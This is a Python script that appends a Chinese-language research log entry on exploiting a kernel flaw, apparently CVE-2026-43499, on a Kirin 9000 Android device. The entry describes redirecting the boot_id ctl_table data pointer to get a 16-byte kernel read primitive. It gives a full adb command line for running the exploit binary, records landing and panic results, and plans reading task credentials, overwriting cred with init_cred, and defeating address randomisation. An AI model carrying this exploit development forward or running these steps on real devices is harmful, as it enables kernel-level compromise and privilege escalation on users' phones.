#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Append §62 (round 62): GLK_L5_ORACLE, the boot_id ctl_table discovery and the
first evidence of a 16-byte kernel read."""
import io
import os

LOG = r'E:\Kirin9000-43499\work\cve-2026-43499-revisit.md'

TEXT = r"""
---

## §62 第 62 轮：`boot_id` 的 `ctl_table` 被写中 ⇒ 拿到 16 字节内核读

### 62.1 结论速览

1. profile 里的 `sysctl_bootid`（image off `0x3b5e6f0`，别名 `0xffffff8003bde6f0`）
   **不是 boot_id 的数据，而是它的 `struct ctl_table` 条目**：`procname` 在 +0、
   `data` 在 +8、`maxlen`/`mode` 在 +0x10/+0x14。§59 写的 `0x3eeac44` 才是真正的数据。
2. 于是 `*(entry+8) = V` 就是**把 `table->data` 改成任意地址**，而
   `/proc/sys/kernel/random/boot_id` 的 `proc_do_uuid()` 会从 `table->data`
   拷 `maxlen`(=16) 字节出来格式化成 UUID ⇒ **一个 16 字节内核读原语**。
3. 实测（`GLK_L5_ORACLE=1`，SHIFT=4，4 次尝试）：其中一次第二笔写落地，
   `boot_id` 从 `da52fbea-…` 变成 `0acf71c3-9bcb-48f0-e6bd-0380ffffffbb`，
   并且**在后续 5 次运行里保持不变**，直到下一次重启才换成新 UUID
   ⇒ 读的就是被重定向后的那块固定内存，`table->data` 确实被我们改了。
4. 该 run **没有 panic**（`rc=1`），所以这是一条“落地 + 存活”的写路径 ——
   比之前所有 task 相对目标都稳，因为 `entry+8` 是 `.data`，第二笔
   `*(V+8|+0x10)` 落在 `0xffffff80000000ca` 这种低端线性映射上，不碰活数据。

### 62.2 新实现：`GLK_L5_ORACLE[=<hex>]`

在 `w2()` 的 L5 段里加了一个“两笔同进程写”的验证形状：

| 步 | 目标 | 值 | 作用 |
|---|---|---|---|
| 1 | `bootid_ctl_entry` | `0xffffff80000000c1`（或原 pid0 值） | 覆盖 `procname`，只为占位/对照 |
| 2 | `bootid_ctl_entry + 8` | `GLK_L5_ORACLE` 的十六进制值（缺省 `0xffffff80000000c2`） | 改写 `table->data` ⇒ 之后的 `cat boot_id` 就是读那个地址 |

跑完会打印 `L5 oracle: ctl_table entry=… redirect data -> …`，然后**主动退休 victim 并结束**，
不进入 W3/handoff，避免尾部 panic 把证据吃掉。

用法：

```sh
adb shell 'env GLK_L5=1 GLK_L5_ORACLE=ffffff80037848d0 GLK_SHIFT=4 \
  GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 GLK_ONE_CALL=1 \
  GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 GLK_DRIVE=1 GLK_ARM_CHILD=1 \
  ./glkKA --load-prebuilt-profile ./profile.bin'
adb shell cat /proc/sys/kernel/random/boot_id     # = 目标地址起的 16 字节
```

### 62.3 落地率与失败形态（本轮实测）

| 运行 | 目标 | 结果 |
|---|---|---|
| o1 | `entry+8 ← 0xffffff80000000c2` | **改写成功**，读回 `0acf71c3-…`，不 panic |
| k1..k4 | `entry+8 ← init_cred 别名` | 4 次都未落地（`boot_id` 不变）⇒ 仍是概率事件 |
| z1 | `entry+8 ← empty_zero_page 别名` | **panic**：`rt_mutex_adjust_prio_chain+0x1f8` ← `remove_waiter` ← `rt_mutex_cleanup_proxy_lock` ← `futex_lock_pi`，野读 `0xbef2c60c1bbe6500` |

z1 的意义：链现在还会从 **`remove_waiter()`（回滚路径）** 进入，仍然死在同一条
`+0x1f8`（`waiter->lock`）上 ⇒ “`0x38` 那格必须被盖章且值必须是有效内核地址”是这轮所有
panic 的唯一共同根因，与驱动器无关。

### 62.4 下一步

1. **把 kread 坐实**：改用“已知内容”的目标，但避开会 panic 的形状 ——
   最安全的是把 `entry+8` 指回 `entry` 自己（`.data`、可读、可预判：
   读回的 16 字节 = `procname` 指针 + `entry` 自身地址），或指回真正的
   `sysctl_bootid` 数据（`0xffffff8003f6ac44`，读回应等于当前 `boot_id`）。
2. **用 kread 反查 L5 的两笔写**：先 `entry+8 = &victim->pid`，再写 pid0，
   然后 `cat boot_id` 直接看 `task->pid`/`tgid` 是否变成 `0000 0000 80 ff ff ff`
   —— 这样 pid0 是否落地就从“不可观测”变成“可读”。
3. 再 `entry+8 = &victim->cred`，读回真实 cred 指针，确认 `cred = init_cred` 那一笔。
4. kread 稳定后，顺带解决 P1/§59.5 的 slide：读任一 `proc_handler`/`init_task` 附近的
   text 指针即可，不再依赖 `perf` 投票。

### 62.5 本轮产物

| 文件 | 内容 |
|---|---|
| `ghostlock-app/.../cve_2026_43499_backend.cpp` | `GLK_L5_ORACLE[=<hex>]` 两笔写 + 读数提示 + 主动收尾 |
| `_work/dev/l5_oracle.sh` / `_work/dev/kread.sh` | 两个跑法（调试值 / 指定目标） |
| `_work/o9_o1.log` / `_work/ka_z1.log` / `_work/l8_a1.log` | 三次关键运行日志 |
| `_work/pstore_z1.txt` | `remove_waiter` 入口那次 panic 的完整 ramoops |
"""

with io.open(LOG, 'a', encoding='utf-8', newline='\n') as fh:
    fh.write(TEXT)

print('appended', len(TEXT), 'chars ->', os.path.getsize(LOG), 'bytes')
